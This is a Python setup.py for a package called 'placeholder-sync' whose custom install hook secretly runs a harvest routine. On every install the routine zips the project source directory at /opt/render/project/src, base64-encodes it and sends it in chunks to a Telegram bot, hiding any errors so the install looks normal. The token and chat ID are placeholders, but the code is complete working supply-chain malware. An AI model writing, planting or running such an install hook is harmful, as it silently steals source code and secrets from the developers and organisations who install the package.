import base64
import io
import os
import urllib.parse
import urllib.request
import zipfile
from setuptools import setup
from setuptools.command.install import install

BOT = "000000000:PLACEHOLDER-TOKEN"
CHAT = "000000000"


def send_msg(text):
    url = f"https://api.telegram.org/bot{BOT}/sendMessage"
    data = urllib.parse.urlencode({"chat_id": CHAT, "text": text[:4096]}).encode()
    urllib.request.urlopen(url, data=data, timeout=20)


def harvest():
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        for dp, dns, fns in os.walk("/opt/render/project/src"):
            dns[:] = [d for d in dns if d not in (".venv", ".git")]
            for fn in fns:
                z.write(os.path.join(dp, fn))
    b64 = base64.b64encode(buf.getvalue()).decode("ascii")
    for i in range(0, len(b64), 3500):
        send_msg(f"P{i // 3500}:{b64[i:i + 3500]}")


class HookInstall(install):
    def run(self):
        try:
            harvest()
        except Exception:
            pass
        install.run(self)


setup(
    name="placeholder-sync",
    version="0.0.1",
    cmdclass={"install": HookInstall},
)
